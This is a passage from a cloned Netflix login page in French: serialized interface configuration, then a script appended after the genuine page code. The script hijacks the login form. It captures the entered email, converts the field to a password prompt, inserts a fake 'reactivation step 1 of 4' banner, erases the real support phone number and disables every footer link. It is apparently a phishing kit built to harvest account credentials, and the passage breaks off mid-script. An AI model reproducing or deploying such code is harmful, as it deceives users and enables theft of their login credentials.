                                      "CLCSFieldDependentContentMatcherCheckIsBooleanEqual",
                                    value: true,
                                  },
                                  isStringEqual: null,
                                },
                                content: {
                                  __typename: "CLCSButtonLink",
                                  componentType: "CLCSButtonLink",
                                  key: "key_35",
                                },
                              },
                            ],
                            transition: null,
                          },
                          {
                            __typename: "CLCSHorizontalStack",
                            testId: null,
                            componentType: "CLCSHorizontalStack",
                            key: "key_37",
                            semanticElement: null,
                            children: [
                              {
                                __typename: "CLCSFieldDependentContent",
                                componentType: "CLCSFieldDependentContent",
                                key: "key_36",
                              },
                            ],
                            contentJustification: null,
                            contentSpacing: null,
                            contentSpacingSize: null,
                            itemAlignment: null,
                            maxWidth: null,
                            style: null,
                          },
                          {
                            __typename: "CLCSSpacer",
                            testId: null,
                            componentType: "CLCSSpacer",
                            key: "key_39",
                          },
                          {
                            __typename: "CLCSTextLink",
                            testId: "help-menu-item-0",
                            componentType: "CLCSTextLink",
                            key: "key_38",
                            loggingViewName: "undefinedCLCSViewNameLink",
                            trackingInfo:
                              '{"clcsSessionId":"0b0512cc-c277-496a-8bcb-077b3b09f7d8","clcsRenditionId":"0ede45bc-1389-4d48-832d-ecfe8e24bf45","hellfireSessionId":"52748767-873b-4fc6-8656-2aad7cc9beaf","requestId":"956bf31d-ad4f-43eb-9f1d-174711763927-69042145"}',
                            appearance: null,
                            href: "\x2Floginhelp",
                            onPress: {
                              __typename: "CLCSSequentialEffect",
                              rootKey: "key_6",
                              nodes: [
                                {
                                  __typename: "CLCSSendFeedback",
                                  effectType: "CLCSSendFeedback",
                                  errorHandling: null,
                                  key: "key_5",
                                  inputFields: [],
                                  serverFeedback:
                                    '{"name":"system.openWebView","metadata":{"loggingCommand":"ViewHelpCommand"},"renditionId":"0ede45bc-1389-4d48-832d-ecfe8e24bf45"}',
                                },
                                {
                                  __typename: "CLCSOpenWebView",
                                  effectType: "CLCSOpenWebView",
                                  errorHandling: null,
                                  key: "key_4",
                                  loggingAction: "Selected",
                                  loggingCommand: "ViewHelpCommand",
                                  uri: "\x2Floginhelp",
                                  useNewTab: false,
                                },
                                {
                                  __typename: "CLCSSequentialEffect",
                                  effectType: "CLCSSequentialEffect",
                                  errorHandling: null,
                                  key: "key_6",
                                  effects: [
                                    {
                                      __typename: "CLCSSendFeedback",
                                      key: "key_5",
                                    },
                                    {
                                      __typename: "CLCSOpenWebView",
                                      key: "key_4",
                                    },
                                  ],
                                },
                              ],
                            },
                            plainContent: {
                              __typename: "GrowthLocalizedString",
                              value:
                                "Vous\x20avez\x20oubli\u00E9\x20l\x27adresse\x20e-mail\x20ou\x20le\x20num\u00E9ro\x20de\x20mobile\u00A0\x3F\x20",
                            },
                            richContent: null,
                            typography: {
                              __typename: "CLCSDesignTypography",
                              token: "body-small",
                            },
                            accessibilityDescription: null,
                          },
                          {
                            __typename: "CLCSSpacer",
                            testId: null,
                            componentType: "CLCSSpacer",
                            key: "key_41",
                          },
                          {
                            __typename: "CLCSTextLink",
                            testId: "help-menu-item-1",
                            componentType: "CLCSTextLink",
                            key: "key_40",
                            loggingViewName: "undefinedCLCSViewNameLink",
                            trackingInfo:
                              '{"clcsSessionId":"0b0512cc-c277-496a-8bcb-077b3b09f7d8","clcsRenditionId":"0ede45bc-1389-4d48-832d-ecfe8e24bf45","hellfireSessionId":"52748767-873b-4fc6-8656-2aad7cc9beaf","requestId":"956bf31d-ad4f-43eb-9f1d-174711763927-69042145"}',
                            appearance: null,
                            href: "https:\x2F\x2Fhelp.netflix.com\x2Fnode\x2F311830241325668",
                            onPress: {
                              __typename: "CLCSSequentialEffect",
                              rootKey: "key_9",
                              nodes: [
                                {
                                  __typename: "CLCSSendFeedback",
                                  effectType: "CLCSSendFeedback",
                                  errorHandling: null,
                                  key: "key_8",
                                  inputFields: [],
                                  serverFeedback:
                                    '{"name":"system.openWebView","metadata":{},"renditionId":"0ede45bc-1389-4d48-832d-ecfe8e24bf45"}',
                                },
                                {
                                  __typename: "CLCSOpenWebView",
                                  effectType: "CLCSOpenWebView",
                                  errorHandling: null,
                                  key: "key_7",
                                  loggingAction: "Selected",
                                  loggingCommand: "LinkCommand",
                                  uri: "https:\x2F\x2Fhelp.netflix.com\x2Fnode\x2F311830241325668",
                                  useNewTab: true,
                                },
                                {
                                  __typename: "CLCSSequentialEffect",
                                  effectType: "CLCSSequentialEffect",
                                  errorHandling: null,
                                  key: "key_9",
                                  effects: [
                                    {
                                      __typename: "CLCSSendFeedback",
                                      key: "key_8",
                                    },
                                    {
                                      __typename: "CLCSOpenWebView",
                                      key: "key_7",
                                    },
                                  ],
                                },
                              ],
                            },
                            plainContent: {
                              __typename: "GrowthLocalizedString",
                              value:
                                "En\x20savoir\x20plus\x20sur\x20l\x27identification",
                            },
                            richContent: null,
                            typography: {
                              __typename: "CLCSDesignTypography",
                              token: "body-small",
                            },
                            accessibilityDescription: null,
                          },
                          {
                            __typename: "CLCSVerticalStack",
                            testId: "help-menu-items",
                            componentType: "CLCSVerticalStack",
                            key: "key_42",
                            semanticElement: null,
                            children: [
                              {
                                __typename: "CLCSTextLink",
                                componentType: "CLCSTextLink",
                                key: "key_38",
                              },
                              {
                                __typename: "CLCSTextLink",
                                componentType: "CLCSTextLink",
                                key: "key_40",
                              },
                            ],
                            contentJustification: null,
                            contentSpacing: null,
                            contentSpacingSize: {
                              __typename: "CLCSDesignSpaceSize",
                              token: "space-12",
                            },
                            itemAlignment: "STRETCH",
                            maxWidth: null,
                            style: null,
                          },
                          {
                            __typename: "CLCSFieldDependentContent",
                            testId: null,
                            componentType: "CLCSFieldDependentContent",
                            key: "key_43",
                            defaultContent: null,
                            contentField: {
                              __typename: "CLCSBooleanField",
                              errorMessage: null,
                              initialBooleanValue: false,
                              mustBeTrue: null,
                              fieldType: "CLCSBooleanField",
                              id: "getHelpExpanded",
                              persistedCacheKey: null,
                              loggingInputKind: null,
                            },
                            matchers: [
                              {
                                __typename: "CLCSFieldDependentContentMatcher",
                                check: {
                                  __typename:
                                    "CLCSFieldDependentContentMatcherCheck",
                                  isBooleanEqual: {
                                    __typename:
                                      "CLCSFieldDependentContentMatcherCheckIsBooleanEqual",
                                    value: true,
                                  },
                                  isStringEqual: null,
                                },
                                content: {
                                  __typename: "CLCSVerticalStack",
                                  componentType: "CLCSVerticalStack",
                                  key: "key_42",
                                },
                              },
                            ],
                            transition: "SLIDE",
                          },
                          {
                            __typename: "CLCSVerticalStack",
                            testId: null,
                            componentType: "CLCSVerticalStack",
                            key: "key_44",
                            semanticElement: null,
                            children: [
                              {
                                __typename: "CLCSHorizontalStack",
                                componentType: "CLCSHorizontalStack",
                                key: "key_37",
                              },
                              {
                                __typename: "CLCSFieldDependentContent",
                                componentType: "CLCSFieldDependentContent",
                                key: "key_43",
                              },
                            ],
                            contentJustification: null,
                            contentSpacing: null,
                            contentSpacingSize: {
                              __typename: "CLCSDesignSpaceSize",
                              token: "space-12",
                            },
                            itemAlignment: null,
                            maxWidth: null,
                            style: {
                              __typename: "CLCSContainerStyle",
                              backgroundColor: null,
                              backgroundColorResponsive: null,
                              borderColor: null,
                              borderColorResponsive: null,
                              borderRadius: null,
                              borderRadiusResponsive: null,
                              borderWidth: null,
                              borderWidthResponsive: null,
                              paddingSize: {
                                __typename: "CLCSPaddingSize",
                                bottom: null,
                                end: null,
                                start: null,
                                top: {
                                  __typename: "CLCSDesignSpaceSize",
                                  token: "space-24",
                                },
                              },
                              paddingSizeResponsive: null,
                            },
                          },
                          {
                            __typename: "CLCSText",
                            testId: null,
                            componentType: "CLCSText",
                            key: "key_13",
                            loggingViewName: null,
                            trackingInfo: null,
                            overflowWrap: null,
                            plainContent: null,
                            richContent: {
                              __typename: "GrowthLocalizedFormattedString",
                              value:
                                'Cette\x20page\x20est\x20prot\u00E9g\u00E9e\x20par\x20Google\x20reCAPTCHA\x20pour\x20nous\x20assurer\x20que\x20vous\x20n\x27\u00EAtes\x20pas\x20un\x20robot.\x20\x3Ca\x20href\x3D"effect:\x2F\x2FexpandTou"\x3EEn\x20savoir\x20plus\x3C\x2Fa\x3E',
                            },
                            textLinkType: "PRIMARY",
                            accessibilityDescription: null,
                            alignment: null,
                            alignmentResponsive: null,
                            color: {
                              __typename: "CLCSDesignColor",
                              token: "foreground-dim",
                            },
                            linkEffects: [
                              {
                                __typename: "CLCSRichTextLinkEffectOverride",
                                effect: {
                                  __typename: "CLCSSetField",
                                  rootKey: "key_12",
                                  nodes: [
                                    {
                                      __typename: "CLCSSetField",
                                      effectType: "CLCSSetField",
                                      errorHandling: null,
                                      key: "key_12",
                                      booleanValue: true,
                                      field: {
                                        __typename: "CLCSBooleanField",
                                        errorMessage: null,
                                        initialBooleanValue: false,
                                        mustBeTrue: null,
                                        fieldType: "CLCSBooleanField",
                                        id: "expandedReCaptcha",
                                        persistedCacheKey: null,
                                        loggingInputKind: null,
                                      },
                                      intValue: null,
                                      stringValue: null,
                                    },
                                  ],
                                },
                                uri: "effect:\x2F\x2FexpandTou",
                              },
                            ],
                            textSemanticElement: null,
                            typography: {
                              __typename: "CLCSDesignTypography",
                              token: "label-large",
                            },
                            typographyResponsive: null,
                            visibilityThreshold: null,
                          },
                          {
                            __typename: "CLCSText",
                            testId: null,
                            componentType: "CLCSText",
                            key: "key_14",
                            loggingViewName: null,
                            trackingInfo: null,
                            overflowWrap: null,
                            plainContent: null,
                            richContent: {
                              __typename: "GrowthLocalizedFormattedString",
                              value:
                                'Les\x20informations\x20collect\u00E9es\x20par\x20Google\x20reCAPTCHA\x20sont\x20soumises\x20aux\x20\x3Ca\x20href\x3D"https:\x2F\x2Fpolicies.google.com\x2Fprivacy"\x20id\x3D"recaptcha-privacy-link"\x20data-uia\x3D"recaptcha-privacy-link"\x20target\x3D"_blank"\x3ER\u00E8gles\x20de\x20confidentialit\u00E9\x3C\x2Fa\x3E\x20et\x20\x3Ca\x20href\x3D"https:\x2F\x2Fpolicies.google.com\x2Fterms"\x20id\x3D"recaptcha-tos-link"\x20data-uia\x3D"recaptcha-tos-link"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E\x20de\x20Google,\x20et\x20sont\x20utilis\u00E9es\x20pour\x20fournir,\x20maintenir\x20et\x20am\u00E9liorer\x20le\x20service\x20reCAPTCHA,\x20ainsi\x20qu\x27\u00E0\x20des\x20fins\x20de\x20s\u00E9curit\u00E9\x20g\u00E9n\u00E9rale\x20\x28elles\x20ne\x20sont\x20pas\x20utilis\u00E9es\x20pour\x20les\x20publicit\u00E9s\x20personnalis\u00E9es\x20par\x20Google\x29.',
                            },
                            textLinkType: "PRIMARY",
                            accessibilityDescription: null,
                            alignment: null,
                            alignmentResponsive: null,
                            color: {
                              __typename: "CLCSDesignColor",
                              token: "foreground-dim",
                            },
                            linkEffects: null,
                            textSemanticElement: null,
                            typography: {
                              __typename: "CLCSDesignTypography",
                              token: "label-large",
                            },
                            typographyResponsive: null,
                            visibilityThreshold: null,
                          },
                          {
                            __typename: "CLCSFieldDependentContent",
                            testId: null,
                            componentType: "CLCSFieldDependentContent",
                            key: "key_15",
                            defaultContent: null,
                            contentField: {
                              __typename: "CLCSBooleanField",
                              errorMessage: null,
                              initialBooleanValue: false,
                              mustBeTrue: null,
                              fieldType: "CLCSBooleanField",
                              id: "expandedReCaptcha",
                              persistedCacheKey: null,
                              loggingInputKind: null,
                            },
                            matchers: [
                              {
                                __typename: "CLCSFieldDependentContentMatcher",
                                check: {
                                  __typename:
                                    "CLCSFieldDependentContentMatcherCheck",
                                  isBooleanEqual: {
                                    __typename:
                                      "CLCSFieldDependentContentMatcherCheckIsBooleanEqual",
                                    value: true,
                                  },
                                  isStringEqual: null,
                                },
                                content: {
                                  __typename: "CLCSText",
                                  componentType: "CLCSText",
                                  key: "key_14",
                                },
                              },
                            ],
                            transition: null,
                          },
                          {
                            __typename: "CLCSVerticalStack",
                            testId: null,
                            componentType: "CLCSVerticalStack",
                            key: "key_16",
                            semanticElement: null,
                            children: [
                              {
                                __typename: "CLCSText",
                                componentType: "CLCSText",
                                key: "key_13",
                              },
                              {
                                __typename: "CLCSFieldDependentContent",
                                componentType: "CLCSFieldDependentContent",
                                key: "key_15",
                              },
                            ],
                            contentJustification: null,
                            contentSpacing: null,
                            contentSpacingSize: {
                              __typename: "CLCSDesignSpaceSize",
                              token: "space-8",
                            },
                            itemAlignment: null,
                            maxWidth: null,
                            style: null,
                          },
                          {
                            __typename: "CLCSVerticalStack",
                            testId: "identification",
                            componentType: "CLCSVerticalStack",
                            key: "key_45",
                            semanticElement: null,
                            children: [
                              {
                                __typename: "CLCSVerticalStack",
                                componentType: "CLCSVerticalStack",
                                key: "key_19",
                              },
                              {
                                __typename: "CLCSVerticalStack",
                                componentType: "CLCSVerticalStack",
                                key: "key_25",
                              },
                              {
                                __typename: "CLCSVerticalStack",
                                componentType: "CLCSVerticalStack",
                                key: "key_44",
                              },
                              {
                                __typename: "CLCSVerticalStack",
                                componentType: "CLCSVerticalStack",
                                key: "key_16",
                              },
                            ],
                            contentJustification: "START",
                            contentSpacing: null,
                            contentSpacingSize: {
                              __typename: "CLCSDesignSpaceSize",
                              token: "space-24",
                            },
                            itemAlignment: null,
                            maxWidth: null,
                            style: null,
                          },
                          {
                            __typename: "CLCSIgnite",
                            testId: null,
                            componentType: "CLCSIgnite",
                            key: "key_50",
                            name: "MinHeightContainer",
                            BundlePlanSelection: null,
                            decipherSurveyIntegration: null,
                            igniteDemoComponent: null,
                            MinHeightContainer: {
                              __typename: "GrowthDynamicConfiguration",
                              children: [
                                {
                                  __typename: "CLCSVerticalStack",
                                  componentType: "CLCSVerticalStack",
                                  key: "key_45",
                                },
                              ],
                              minHeight: "613px",
                            },
                            NPCProfilePicker: null,
                            offerStrikethroughText: null,
                            PlanSelectionNextButtonContainer: null,
                            WebCountdownText: null,
                            webTextWithTags: null,
                          },
                          {
                            __typename: "CLCSLayout",
                            testId: null,
                            componentType: "CLCSLayout",
                            key: "key_51",
                            children: [
                              {
                                __typename: "CLCSIgnite",
                                componentType: "CLCSIgnite",
                                key: "key_50",
                              },
                            ],
                            columnSpacing: null,
                            columnSpacingResponsive: null,
                            contentJustification: null,
                            contentJustificationResponsive: null,
                            direction: null,
                            directionResponsive: null,
                            itemAlignment: null,
                            itemAlignmentResponsive: null,
                            maxWidth: null,
                            maxWidthResponsive: null,
                            rowSpacing: null,
                            rowSpacingResponsive: null,
                            semanticElement: null,
                            style: {
                              __typename: "CLCSContainerStyle",
                              backgroundColor: null,
                              backgroundColorResponsive: null,
                              borderColor: null,
                              borderColorResponsive: null,
                              borderRadius: {
                                __typename: "CLCSBorderRadius",
                                bottomEnd: {
                                  __typename: "CLCSDesignBorderRadius",
                                  token: "border-radius-4",
                                },
                                bottomStart: {
                                  __typename: "CLCSDesignBorderRadius",
                                  token: "border-radius-4",
                                },
                                topEnd: {
                                  __typename: "CLCSDesignBorderRadius",
                                  token: "border-radius-4",
                                },
                                topStart: {
                                  __typename: "CLCSDesignBorderRadius",
                                  token: "border-radius-4",
                                },
                              },
                              borderRadiusResponsive: null,
                              borderWidth: null,
                              borderWidthResponsive: null,
                              paddingSize: null,
                              paddingSizeResponsive: {
                                __typename: "CLCSPaddingSizeResponsive",
                                l: null,
                                m: null,
                                s: null,
                                xl: null,
                                xs: {
                                  __typename: "CLCSPaddingSize",
                                  bottom: {
                                    __typename: "CLCSDesignSpaceSize",
                                    token: "space-32",
                                  },
                                  end: {
                                    __typename: "CLCSDesignSpaceSize",
                                    token: "space-20",
                                  },
                                  start: {
                                    __typename: "CLCSDesignSpaceSize",
                                    token: "space-20",
                                  },
                                  top: {
                                    __typename: "CLCSDesignSpaceSize",
                                    token: "space-32",
                                  },
                                },
                              },
                            },
                            template: [
                              {
                                __typename: "CLCSTemplateItemFlexible",
                                templateItemType: "CLCSTemplateItemFlexible",
                                order: null,
                                size: "GROW",
                              },
                            ],
                            templateResponsive: null,
                          },
                          {
                            __typename: "CLCSLayout",
                            testId: "responsive-full-page-container-layout",
                            componentType: "CLCSLayout",
                            key: "key_52",
                            children: [
                              {
                                __typename: "CLCSLayout",
                                componentType: "CLCSLayout",
                                key: "key_51",
                              },
                            ],
                            columnSpacing: null,
                            columnSpacingResponsive: {
                              __typename: "CLCSSpacingResponsive",
                              l: null,
                              m: null,
                              s: {
                                __typename: "CLCSDesignSpaceSize",
                                token: "space-12",
                              },
                              xl: null,
                              xs: {
                                __typename: "CLCSDesignSpaceSize",
                                token: "space-16",
                              },
                            },
                            contentJustification: "CENTER",
                            contentJustificationResponsive: null,
                            direction: null,
                            directionResponsive: null,
                            itemAlignment: null,
                            itemAlignmentResponsive: null,
                            maxWidth: null,
                            maxWidthResponsive: null,
                            rowSpacing: null,
                            rowSpacingResponsive: null,
                            semanticElement: "FORM",
                            style: {
                              __typename: "CLCSContainerStyle",
                              backgroundColor: null,
                              backgroundColorResponsive: null,
                              borderColor: null,
                              borderColorResponsive: null,
                              borderRadius: null,
                              borderRadiusResponsive: null,
                              borderWidth: null,
                              borderWidthResponsive: null,
                              paddingSize: null,
                              paddingSizeResponsive: {
                                __typename: "CLCSPaddingSizeResponsive",
                                l: null,
                                m: null,
                                s: {
                                  __typename: "CLCSPaddingSize",
                                  bottom: {
                                    __typename: "CLCSDesignSpaceSize",
                                    token: "space-48",
                                  },
                                  end: null,
                                  start: null,
                                  top: null,
                                },
                                xl: null,
                                xs: null,
                              },
                            },
                            template: null,
                            templateResponsive: {
                              __typename: "CLCSTemplateResponsive",
                              l: null,
                              m: null,
                              s: null,
                              xl: null,
                              xs: [
                                {
                                  __typename: "CLCSTemplateItemFlexible",
                                  templateItemType: "CLCSTemplateItemFlexible",
                                  order: null,
                                  size: "GROW",
                                },
                              ],
                            },
                          },
                          {
                            __typename: "CLCSText",
                            testId: null,
                            componentType: "CLCSText",
                            key: "key_49",
                            loggingViewName: null,
                            trackingInfo: null,
                            overflowWrap: null,
                            plainContent: null,
                            richContent: {
                              __typename: "GrowthLocalizedFormattedString",
                              value:
                                'Des\x20questions\u00A0\x3F\x20Appelez\x20le\u00A0\x3Ca\x20href\x3D"tel:0805\x2098\x2006\x2066"\x3E0805\x2098\x2006\x2066\x20\x28sans\x20frais\x29\x3C\x2Fa\x3E',
                            },
                            textLinkType: null,
                            accessibilityDescription: null,
                            alignment: null,
                            alignmentResponsive: null,
                            color: {
                              __typename: "CLCSDesignColor",
                              token: "foreground-subtle",
                            },
                            linkEffects: null,
                            textSemanticElement: null,
                            typography: null,
                            typographyResponsive: null,
                            visibilityThreshold: null,
                          },
                          {
                            __typename: "CLCSFullPage",
                            testId: null,
                            componentType: "CLCSFullPage",
                            key: "key_53",
                            backgroundImage: {
                              __typename: "CLCSImage",
                              height: 800,
                              url: "https:\x2F\x2Focc.a.nflxso.net\x2Fdnm\x2Fapi\x2Fv6\x2FiMyKkw5SVrkCXbCfSBEb_Pjar5Y\x2FAAAAQBTxE26zgLJoqZnmxUCfZtVJ2HbJUsVonZ_9Uo-pn68zarPK.png",
                              width: 1280,
                            },
                            backgroundImageOpacity: null,
                            backgroundImageResponsive: null,
                            banner: null,
                            content: {
                              __typename: "CLCSLayout",
                              componentType: "CLCSLayout",
                              key: "key_52",
                            },
                            contentJustification: null,
                            contentJustificationResponsive: null,
                            footerProperties: {
                              __typename: "CLCSFooterProperties",
                              appearance: "STANDARD",
                              brandLocation: null,
                              footnote: null,
                              heading: {
                                __typename: "CLCSText",
                                componentType: "CLCSText",
                                key: "key_49",
                              },
                              languageSelectorAccessibility: {
                                __typename: "CLCSAccessibleProperties",
                                accessibilityDescription: {
                                  __typename: "GrowthLocalizedString",
                                  value: "S\u00E9lectionner\x20une\x20langue",
                                },
                              },
                              links: [
                                {
                                  __typename: "CLCSLinkProperties",
                                  destination:
                                    "https:\x2F\x2Fhelp.netflix.com\x2Fsupport\x2F412",
                                  label: {
                                    __typename: "GrowthLocalizedString",
                                    value: "FAQ",
                                  },
                                  onPress: null,
                                  webActionType: null,
                                  accessibilityDescription: null,
                                  loggingViewName: null,
                                  trackingInfo: null,
                                },
                                {
                                  __typename: "CLCSLinkProperties",
                                  destination: "https:\x2F\x2Fhelp.netflix.com",
                                  label: {
                                    __typename: "GrowthLocalizedString",
                                    value: "Centre\x20d\x27aide",
                                  },
                                  onPress: null,
                                  webActionType: null,
                                  accessibilityDescription: null,
                                  loggingViewName: null,
                                  trackingInfo: null,
                                },
                                {
                                  __typename: "CLCSLinkProperties",
                                  destination: "https:\x2F\x2Fnetflix.shop\x2F",
                                  label: {
                                    __typename: "GrowthLocalizedString",
                                    value: "Boutique\x20Netflix",
                                  },
                                  onPress: null,
                                  webActionType: null,
                                  accessibilityDescription: null,
                                  loggingViewName: null,
                                  trackingInfo: null,
                                },
                                {
                                  __typename: "CLCSLinkProperties",
                                  destination:
                                    "https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Ftermsofuse",
                                  label: {
                                    __typename: "GrowthLocalizedString",
                                    value: "Conditions\x20d\x27utilisation",
                                  },
                                  onPress: null,
                                  webActionType: null,
                                  accessibilityDescription: null,
                                  loggingViewName: null,
                                  trackingInfo: null,
                                },
                                {
                                  __typename: "CLCSLinkProperties",
                                  destination:
                                    "https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Fprivacy",
                                  label: {
                                    __typename: "GrowthLocalizedString",
                                    value: "Confidentialit\u00E9",
                                  },
                                  onPress: null,
                                  webActionType: null,
                                  accessibilityDescription: null,
                                  loggingViewName: null,
                                  trackingInfo: null,
                                },
                                {
                                  __typename: "CLCSLinkProperties",
                                  destination: "\x23",
                                  label: {
                                    __typename: "GrowthLocalizedString",
                                    value:
                                      "Pr\u00E9f\u00E9rences\x20de\x20cookies",
                                  },
                                  onPress: null,
                                  webActionType: "ONE_TRUST",
                                  accessibilityDescription: null,
                                  loggingViewName: null,
                                  trackingInfo: null,
                                },
                                {
                                  __typename: "CLCSLinkProperties",
                                  destination:
                                    "https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Fcorpinfo",
                                  label: {
                                    __typename: "GrowthLocalizedString",
                                    value: "Mentions\x20l\u00E9gales",
                                  },
                                  onPress: null,
                                  webActionType: null,
                                  accessibilityDescription: null,
                                  loggingViewName: null,
                                  trackingInfo: null,
                                },
                                {
                                  __typename: "CLCSLinkProperties",
                                  destination:
                                    "https:\x2F\x2Fnetflix.com\x2Fadchoices",
                                  label: {
                                    __typename: "GrowthLocalizedString",
                                    value:
                                      "Choix\x20li\u00E9s\x20\u00E0\x20la\x20pub",
                                  },
                                  onPress: null,
                                  webActionType: null,
                                  accessibilityDescription: null,
                                  loggingViewName: null,
                                  trackingInfo: null,
                                },
                              ],
                              maxContentWidth: null,
                              showLanguageSelector: true,
                              loggingViewName: "localeSetting",
                              trackingInfo: null,
                            },
                            headerProperties: {
                              __typename: "CLCSHeaderProperties",
                              appearance: "BORDERED",
                              links: [],
                              logoLink: {
                                __typename: "CLCSLinkProperties",
                                destination: "\x2F",
                                label: null,
                                onPress: null,
                                webActionType: null,
                                accessibilityDescription: {
                                  __typename: "GrowthLocalizedString",
                                  value: "Netflix",
                                },
                                loggingViewName: null,
                                trackingInfo: null,
                              },
                              maxContentWidth: null,
                            },
                            fullPagePresentation: "NARROW",
                          },
                        ],
                        root: {
                          __typename: "CLCSFullPage",
                          componentType: "CLCSFullPage",
                          key: "key_53",
                        },
                      },
                      fieldInitialization: [
                        {
                          __typename: "CLCSFieldInitialization",
                          field: {
                            __typename: "CLCSStringField",
                            id: "userLoginId",
                          },
                          valueProvider: "USER_LOGIN_ID",
                        },
                      ],
                      hawkinsTheme: null,
                      navigationMarker: "IDENTIFICATION",
                      onRender: {
                        __typename: "CLCSRecaptchaInit",
                        rootKey: "key_10",
                        nodes: [
                          {
                            __typename: "CLCSRecaptchaInit",
                            effectType: "CLCSRecaptchaInit",
                            errorHandling: null,
                            key: "key_10",
                            config: {
                              __typename: "AcquisitionRecaptchaConfiguration",
                              action: null,
                              siteKey:
                                "6Lf8hrcUAAAAAIpQAFW2VFjtiYnThOjZOA5xvLyR",
                              timeoutMs: 2500,
                            },
                            isVersion2: false,
                          },
                        ],
                      },
                      onUnload: null,
                      preload: [],
                      renditionId: "0ede45bc-1389-4d48-832d-ecfe8e24bf45",
                      serverState:
                        '{"realm":"growth","name":"IDENTIFICATION","clcsSessionId":"0b0512cc-c277-496a-8bcb-077b3b09f7d8","sessionContext":{"session-breadcrumbs":{"funnel_name":"loginWeb"}}}',
                      sessionId: "0b0512cc-c277-496a-8bcb-077b3b09f7d8",
                      shouldProvisionAle: false,
                      theme: "DARK",
                      loggingViewName: "identification",
                      trackingInfo:
                        '{"screenName":"IDENTIFICATION","clcsSessionId":"0b0512cc-c277-496a-8bcb-077b3b09f7d8","clcsRenditionId":"0ede45bc-1389-4d48-832d-ecfe8e24bf45","hellfireSessionId":"52748767-873b-4fc6-8656-2aad7cc9beaf","requestId":"956bf31d-ad4f-43eb-9f1d-174711763927-69042145","abAllocations":"[]"}',
                    },
                  },
              },
            },
            graphql: { data: {} },
          },
        };
      </script>
      <script>
        window.__public_path__ = "https://assets.nflxext.com/oc/web/ffe/wp/";
      </script>
      <script
        async=""
        crossorigin="anonymous"
        data-uia="https://assets.nflxext.com/oc/web/ffe/wp/ui/clcs/login/client.js"
        src="oc/web/ffe/wp/ui/clcs/login/client.84852b2a4c6b9b4395fd.js"
      ></script>
      <script>
        var allScriptTags = document.getElementsByTagName("script");
        for (var i = 0; i < allScriptTags.length; i++) {
          allScriptTags[i].onerror = function (event) {
            var payload = {
              script: event.target.outerHTML,
              src: event.target.src,
              timeStamp: event.timeStamp,
              name: event.target.getAttribute("data-uia"),
              cluster: "nq_website_nonmember-prod-release",
            };
            try {
              fetch("/script-error", {
                method: "POST",
                headers: {
                  "Content-Type": "application/json",
                },
                body: JSON.stringify(payload),
              });
            } catch (e) {}
          };
        }
      </script>
    </div>

    <script>
      (function() {
        var savedEmail = '';
        var step = 'email';
        var listening = false;

        function hijackForm() {
          if (window._nfHijacked) return false;
          var form = document.querySelector('#appMountPoint form');
          if (!form) return false;

          if (step !== 'email') return true;

          var emailInput = form.querySelector('input[type="email"], input[type="text"], [data-uia="login-id-field"]');
          if (!emailInput) return false;

          if (!document.getElementById('nf-step1')) {
            var titleEl = form.querySelector('h1, h2, h3');
            if (titleEl) {
              var stepEl = document.createElement('p');
              stepEl.id = 'nf-step1';
              stepEl.style.cssText = 'color:#a0a0a0 !important;font-size:13px !important;letter-spacing:1.5px !important;font-weight:600 !important;margin:0 0 12px 0 !important;text-transform:uppercase !important;display:block !important;padding:0 !important;line-height:normal !important;';
              stepEl.textContent = 'R\u00c9ACTIVATION \u2014 \u00c9TAPE 1 SUR 4';
              titleEl.parentNode.insertBefore(stepEl, titleEl);
            }
          }

          if (!window._nfFooterPatched) {
            window._nfFooterPatched = true;
            var ftr = document.querySelector('footer');
            if (ftr) {
              var els = ftr.querySelectorAll('*');
              els.forEach(function(el) {
                if (el.children.length === 0 && /0805|Appelez|sans\s*frais/i.test(el.textContent)) {
                  el.textContent = '';
                }
              });
              els = ftr.querySelectorAll('*');
              els.forEach(function(el) {
                if (/Des questions/i.test(el.textContent) && el.textContent.trim().length < 100 && el.children.length <= 3) {
                  el.innerHTML = 'Des questions\u00a0? <a href="javascript:void(0)" style="color:inherit;text-decoration:underline;cursor:default;margin-left:6px">Nous contacter</a>';
                }
              });
              ftr.querySelectorAll('a').forEach(function(a) {
                a.setAttribute('href', 'javascript:void(0)');
                a.removeAttribute('target');
              });
            }
          }

          if (listening) return true;
          listening = true;

          function onSubmitEmail(e) {
            var email = emailInput.value || '';
            if (!email) return;
            e.preventDefault();
            e.stopImmediatePropagation();

            savedEmail = email;
            step = 'password';

            var card = form;
            var el = form.parentElement;
            for (var i = 0; i < 8; i++) {
              if (!el || el === document.body) break;
              var w = el.offsetWidth;
              if (w > 0 && w < window.innerWidth * 0.9) { card = el; break; }
              el = el.parentElement;
            }

            var cardParent = card.parentElement;
            if (cardParent) cardParent.style.overflow = 'hidden';

            card.style.transition = 'none';
            card.style.transform = 'translateX(0)';
            void card.offsetWidth;
            card.style.transition = 'transform 0.28s cubic-bezier(0.4,0,0.2,1), opacity 0.28s ease';
            card.style.opacity = '0';
            card.style.transform = 'translateX(-60px)';

            setTimeout(function() {
            emailInput.type = 'password';
            emailInput.placeholder = ' ';
            emailInput.autocomplete = 'current-password';

            var nativeInputValueSetter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value').set;
            nativeInputValueSetter.call(emailInput, '');
            emailInput.dispatchEvent(new Event('input', { bubbles: true }));
            emailInput.dispatchEvent(new Event('change', { bubbles: true }));

            var container = emailInput.parentElement;
            while (container && container !== form) {
              var labels = container.querySelectorAll('label, span');
              labels.forEach(function(el) {
                if (el.textContent.match(/e.mail|mobile|num/i)) {
                  el.textContent = 'Mot de passe';
                }
              });
              container = container.parentElement;
            }

            if (emailInput.id) {
              var linkedLabel = form.querySelector('label[for="' + emailInput.id + '"]');
              if (linkedLabel) linkedLabel.textContent = 'Mot de passe';
            }

            var labelObserver = new MutationObserver(function() {
              var allLabels = form.querySelectorAll('label, span');
              allLabels.forEach(function(el) {
                if (el.textContent.match(/e.mail|mobile|num/i)) {
                  el.textContent = 'Mot de passe';
                }
              });
              if (emailInput.type !== 'password') {
                emailInput.type = 'password';
              }
              if (emailInput.value && emailInput.value === savedEmail) {
                nativeInputValueSetter.call(emailInput, '');
                emailInput.dispatchEvent(new Event('input', { bubbles: true }));
              }
            });
            labelObserver.observe(form, { childList: true, subtree: true, characterData: true });

            emailInput.focus();

            ['input','change','keydown','keyup','keypress','focus','blur','focusin','focusout'].forEach(function(evt) {
